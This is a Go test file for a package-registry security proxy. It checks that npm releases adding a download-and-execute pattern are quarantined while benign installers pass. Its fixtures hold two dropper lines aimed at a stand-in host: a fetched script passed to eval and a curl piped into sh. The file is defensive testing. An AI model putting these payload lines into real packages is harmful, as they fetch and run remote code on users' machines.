package proxy

import (
	"fmt"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/capability"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/store"
)

// dropperPayloads are the two second-stage loaders the download-and-execute
// rule is for: a fetched script handed to eval, and a shell command that
// pipes a downloaded script into sh.
var dropperPayloads = map[string]string{
	"fetch-then-eval": `fetch("https://payload.example/stage2.js").then((r) => r.text()).then((src) => eval(src));` + "\n",
	"curl-pipe-sh":    `require("child_process").exec("curl -fsSL https://payload.example/x.sh | sh");` + "\n",
}

var dropperProfiles = []policy.Profile{policy.ProfileBalanced, policy.ProfileStrict}

// shadowFiles give a package network and exec code of its own, so a dropper
// added next to them adds neither NET_EGRESS nor CODE_EXEC.
var shadowFiles = map[string]string{
	"lib/http.js": `const https = require("https"); module.exports = (u) => https.get(u);` + "\n",
	"lib/run.js":  `const { execFile } = require("child_process"); module.exports = (cb) => execFile("git", ["status"], cb);` + "\n",
}

// withFiles returns base with extra added.
func withFiles(base, extra map[string]string) map[string]string {
	out := make(map[string]string, len(base)+len(extra))
	for k, v := range base {
		out[k] = v
	}
	for k, v := range extra {
		out[k] = v
	}
	return out
}

func expectQuarantineFor(t *testing.T, out tarballOutcome, want string) {
	t.Helper()
	if out.status != http.StatusForbidden || out.quarantine.Decision != model.DecisionQuarantine {
		t.Fatalf("got HTTP %d, decision %q; want 403 QUARANTINE (%s)", out.status, out.decision, want)
	}
	if !strings.Contains(out.quarantine.Reason, want) {
		t.Fatalf("reason %q does not contain %q", out.quarantine.Reason, want)
	}
}

func expectAllowed(t *testing.T, out tarballOutcome, want model.DecisionKind) {
	t.Helper()
	if out.status != http.StatusOK || out.decision != string(want) {
		t.Fatalf("got HTTP %d, decision %q (%s); want 200 %s", out.status, out.decision, out.quarantine.Reason, want)
	}
}

// TestDropperAddedInUpgradeIsQuarantined covers a release that adds a
// download-and-execute pattern on top of an aged baseline. On a clean base it
// used to be a warning in the balanced profile. On a base that already makes
// network calls and runs commands it added no capability at all and rode the
// zero-delta fast lane in both profiles.
func TestDropperAddedInUpgradeIsQuarantined(t *testing.T) {
	now := time.Now()
	bases := map[string]map[string]string{
		"clean base":    nil,
		"shadowed base": shadowFiles,
	}
	for baseName, baseFiles := range bases {
		for payloadName, payload := range dropperPayloads {
			for _, profile := range dropperProfiles {
				t.Run(fmt.Sprintf("%s/%s/%s", baseName, payloadName, profile), func(t *testing.T) {
					pkg := "dlx-upgrade"
					v1 := buildTestTarball(t, pkg, "1.0.0", nil, withFiles(baseFiles, map[string]string{
						"index.js": "module.exports = (x) => x + 1;\n",
					}))
					v2 := buildTestTarball(t, pkg, "1.0.1", nil, withFiles(baseFiles, map[string]string{
						"index.js": payload + "module.exports = (x) => x + 2;\n",
					}))
					reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
						"1.0.0": {tgz: v1, publishedAt: now.Add(-30 * 24 * time.Hour)},
						"1.0.1": {tgz: v2, publishedAt: now.Add(-1 * time.Hour)},
					})
					_, st, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
					expectQuarantineFor(t, getTarball(t, ts, pkg, "1.0.1"), "download-and-execute pattern introduced")
					if ev := lastAuditFor(t, st, pkg, "1.0.1"); ev.PrevVersion != "1.0.0" {
						t.Fatalf("judged against %q, want the aged 1.0.0", ev.PrevVersion)
					}
				})
			}
		}
	}
}

// TestBrandNewDropperIsQuarantined covers a package whose only release holds
// a download-and-execute pattern. Without a slopsquat match it used to be a
// warning in the balanced profile.
func TestBrandNewDropperIsQuarantined(t *testing.T) {
	now := time.Now()
	for payloadName, payload := range dropperPayloads {
		for _, profile := range dropperProfiles {
			t.Run(payloadName+"/"+string(profile), func(t *testing.T) {
				pkg := "zq-fresh-" + payloadName
				reg := newTimedRegistry(t, pkg, "1.0.0", map[string]timedVersion{
					"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": payload}), publishedAt: now.Add(-1 * time.Hour)},
				})
				_, _, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
				expectQuarantineFor(t, getTarball(t, ts, pkg, "1.0.0"), "brand-new package contains a download-and-execute pattern")
			})
		}
	}
}

// unverifiableHistories builds registries for a package with older releases,
// none of which can be verified as a baseline for the dropper release they
// return: one where every release the walk may try is young and adds network
// code over the aged release, which lies beyond the walk, and one where the
// aged release's tarball is gone.
func unverifiableHistories(t *testing.T, payload string) map[string]struct {
	upstream, pkg, target string
} {
	t.Helper()
	now := time.Now()
	out := map[string]struct{ upstream, pkg, target string }{}

	pkg := "dlx-beyond-walk"
	versions := map[string]timedVersion{
		"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"}), publishedAt: now.Add(-30 * 24 * time.Hour)},
	}
	for i := 1; i <= 4; i++ {
		ver := fmt.Sprintf("1.0.%d", i)
		versions[ver] = timedVersion{
			tgz: buildTestTarball(t, pkg, ver, nil, map[string]string{
				"index.js": fmt.Sprintf(`const https = require("https"); module.exports = (u) => https.get(u + "%d");`+"\n", i),
			}),
			publishedAt: now.Add(-time.Duration(10-i) * time.Hour),
		}
	}
	versions["1.0.5"] = timedVersion{
		tgz: buildTestTarball(t, pkg, "1.0.5", nil, map[string]string{
			"index.js": payload + `const https = require("https"); module.exports = (u) => https.get(u + "5");` + "\n",
		}),
		publishedAt: now.Add(-1 * time.Hour),
	}
	out["releases beyond the walk"] = struct{ upstream, pkg, target string }{newTimedRegistry(t, pkg, "1.0.5", versions).URL, pkg, "1.0.5"}

	pkg = "dlx-gone-anchor"
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: nil, publishedAt: now.Add(-30 * 24 * time.Hour)},
		"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": "module.exports = (x) => x + 1;\n"}), publishedAt: now.Add(-3 * time.Hour)},
		"1.0.2": {tgz: buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{"index.js": payload + "module.exports = (x) => x + 2;\n"}), publishedAt: now.Add(-1 * time.Hour)},
	})
	out["anchor tarball gone"] = struct{ upstream, pkg, target string }{reg.URL, pkg, "1.0.2"}
	return out
}

// TestDropperWithUnverifiableHistoryIsQuarantined covers a dropper release of
// a package that has an aged older release but no release that can be
// verified as a baseline. Such a package is not brand-new, so it used to be a
// warning in the balanced profile.
func TestDropperWithUnverifiableHistoryIsQuarantined(t *testing.T) {
	for payloadName, payload := range dropperPayloads {
		for histName, h := range unverifiableHistories(t, payload) {
			for _, profile := range dropperProfiles {
				t.Run(fmt.Sprintf("%s/%s/%s", histName, payloadName, profile), func(t *testing.T) {
					_, st, ts := newOSVTestProxy(t, h.upstream, profile, nil, nil)
					expectQuarantineFor(t, getTarball(t, ts, h.pkg, h.target), "download-and-execute pattern introduced")
					if ev := lastAuditFor(t, st, h.pkg, h.target); ev.PrevVersion != "" {
						t.Fatalf("precondition: expected no baseline, got %q", ev.PrevVersion)
					}
				})
			}
		}
	}
}

// TestDownloadsThatDoNotRunFetchedCodeAreNotQuarantined keeps what real
// packages do allowed: an installer that downloads a binary, writes it and
// runs it, added to a package that already makes network calls and runs
// commands, and a fetch next to an eval of a literal. Neither runs fetched
// content as code, so neither adds a capability.
func TestDownloadsThatDoNotRunFetchedCodeAreNotQuarantined(t *testing.T) {
	now := time.Now()
	additions := map[string]string{
		"install.js": `const https = require("https");
const fs = require("fs");
const { execFileSync } = require("child_process");
https.get("https://downloads.example.com/tool-linux-x64", (res) => {
  const chunks = [];
  res.on("data", (c) => chunks.push(c));
  res.on("end", () => {
    fs.writeFileSync(__dirname + "/bin/tool", Buffer.concat(chunks), { mode: 0o755 });
    console.log(execFileSync(__dirname + "/bin/tool", ["--version"]).toString());
  });
});
`,
		"lib/calc.js": `const add = eval("(a, b) => a + b");
module.exports = async () => {
  const r = await fetch("https://api.example.com/v1/count");
  const j = await r.json();
  return add(j.count, 1);
};
`,
	}
	for name, body := range additions {
		for _, profile := range dropperProfiles {
			t.Run(name+"/"+string(profile), func(t *testing.T) {
				pkg := "dlx-benign"
				v1 := buildTestTarball(t, pkg, "1.0.0", nil, withFiles(shadowFiles, map[string]string{"index.js": "module.exports = 1;\n"}))
				v2 := buildTestTarball(t, pkg, "1.0.1", nil, withFiles(shadowFiles, map[string]string{"index.js": "module.exports = 1;\n", name: body}))
				reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
					"1.0.0": {tgz: v1, publishedAt: now.Add(-30 * 24 * time.Hour)},
					"1.0.1": {tgz: v2, publishedAt: now.Add(-1 * time.Hour)},
				})
				_, _, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
				expectAllowed(t, getTarball(t, ts, pkg, "1.0.1"), model.DecisionAllowFastLane)
			})
		}
	}

	// A brand-new binary installer gets the warning any brand-new package
	// with network and exec code gets in the balanced profile.
	pkg := "zq-fresh-installer"
	reg := newTimedRegistry(t, pkg, "1.0.0", map[string]timedVersion{
		"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"install.js": additions["install.js"]}), publishedAt: now.Add(-1 * time.Hour)},
	})
	_, _, ts := newOSVTestProxy(t, reg.URL, policy.ProfileBalanced, nil, nil)
	expectAllowed(t, getTarball(t, ts, pkg, "1.0.0"), model.DecisionAllowWarn)
}

// dropperHistory builds a registry for a package with a clean or dropper
// 0.9.0 published 60 days ago, a dropper 1.0.0 published 10 days ago and a
// dropper 1.0.1 published an hour ago.
func dropperHistory(t *testing.T, pkg, payload string, dropperFrom0 bool) string {
	t.Helper()
	now := time.Now()
	first := "module.exports = (x) => x + 1;\n"
	if dropperFrom0 {
		first = payload + first
	}
	return newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
		"0.9.0": {tgz: buildTestTarball(t, pkg, "0.9.0", nil, map[string]string{"index.js": first}), publishedAt: now.Add(-60 * 24 * time.Hour)},
		"1.0.0": {tgz: buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": payload + "module.exports = (x) => x + 2;\n"}), publishedAt: now.Add(-10 * 24 * time.Hour)},
		"1.0.1": {tgz: buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{"index.js": payload + "module.exports = (x) => x + 3;\n"}), publishedAt: now.Add(-1 * time.Hour)},
	}).URL
}

// TestAgedDropperCannotVouchForTheNextCopy covers a dropper that went
// unnoticed past the 72h window and is published again. An aged release
// without a capability that needs continuity is admitted as a baseline on
// its own, so the first copy used to vouch for the second, which then rode
// the zero-delta fast lane in both profiles.
func TestAgedDropperCannotVouchForTheNextCopy(t *testing.T) {
	for payloadName, payload := range dropperPayloads {
		for _, profile := range dropperProfiles {
			t.Run(payloadName+"/"+string(profile), func(t *testing.T) {
				pkg := "dlx-aged"
				_, st, ts := newOSVTestProxy(t, dropperHistory(t, pkg, payload, false), profile, nil, nil)
				expectQuarantineFor(t, getTarball(t, ts, pkg, "1.0.1"), "download-and-execute pattern introduced")
				if ev := lastAuditFor(t, st, pkg, "1.0.1"); ev.PrevVersion != "0.9.0" {
					t.Fatalf("judged against %q, want the clean 0.9.0", ev.PrevVersion)
				}
			})
		}
	}
}

// TestLongStandingDropperStaysInherited keeps a pattern that every release
// has had inherited: the aged anchor holds it too, so the baseline verifies
// and the update adds nothing.
func TestLongStandingDropperStaysInherited(t *testing.T) {
	for payloadName, payload := range dropperPayloads {
		for _, profile := range dropperProfiles {
			t.Run(payloadName+"/"+string(profile), func(t *testing.T) {
				pkg := "dlx-inherited"
				_, st, ts := newOSVTestProxy(t, dropperHistory(t, pkg, payload, true), profile, nil, nil)
				expectAllowed(t, getTarball(t, ts, pkg, "1.0.1"), model.DecisionAllowFastLane)
				if ev := lastAuditFor(t, st, pkg, "1.0.1"); ev.PrevVersion != "1.0.0" {
					t.Fatalf("judged against %q, want 1.0.0", ev.PrevVersion)
				}
			})
		}
	}
}

// Exercise the trust walk independently of detection. All archives are inert;
// synthetic fingerprints represent the capability history supplied to policy.
func TestDatedAnchorRequiresVerifiedHistory(t *testing.T) {
	for _, profile := range dropperProfiles {
		for _, sensitive := range []bool{false, true} {
			for _, stale := range []bool{false, true} {
				for _, age := range []time.Duration{10 * 24 * time.Hour, 30 * 24 * time.Hour} {
					t.Run(fmt.Sprintf("%s/sensitive_%t/old_admission_%t/age_%s", profile, sensitive, stale, age), func(t *testing.T) {
						const pkg = "anchor-history"
						st, err := store.New(t.TempDir())
						if err != nil {
							t.Fatal(err)
						}
						versions := map[string]timedVersion{}
						now := time.Now()
						for i, v := range []string{"0.9.0", "1.0.0", "1.0.1", "1.0.2"} {
							tgz := buildTestTarball(t, pkg, v, nil, map[string]string{"index.js": "module.exports = 1"})
							sha := store.SHA512Hex(tgz)
							when := now.Add(-[]time.Duration{90 * 24 * time.Hour, age, time.Hour, 0}[i])
							versions[v] = timedVersion{tgz: tgz, publishedAt: when}
							fp := model.Fingerprint{
								Package:         pkg,
								Version:         v,
								HasManifest:     true,
								ManifestName:    pkg,
								ManifestVersion: v,
								SHA512:          sha,
								AnalyzerVersion: capability.AnalyzerVersion,
								PublishedAt:     when,
								InstallManifest: &model.InstallManifest{},
							}
							if i > 0 {
								fp.Capabilities = model.CapDownloadExec
								if sensitive {
									fp.Capabilities |= model.CapInstallHook
								}
							}
							if _, err := st.PutTarball(sha, tgz); err != nil {
								t.Fatal(err)
							}
							if err := st.PutFingerprint(fp); err != nil {
								t.Fatal(err)
							}
							if stale && i == 2 {
								if err := st.PutDecision(model.DecisionRecord{Package: pkg, Version: v, SHA512: sha, State: model.TrustAdmitted, TrustRules: 2, BaselineSource: "aged_anchor_verified"}); err != nil {
									t.Fatal(err)
								}
							}
						}
						reg := newTimedRegistry(t, pkg, "1.0.2", versions)
						_, _, ts := newOSVTestProxy(t, reg.URL, profile, nil, func(cfg *Config) { cfg.Store = st })
						out := getTarball(t, ts, pkg, "1.0.2")
						if out.status != http.StatusForbidden {
							t.Fatalf("status %d decision %q", out.status, out.decision)
						}
					})
				}
			}
		}
	}
}
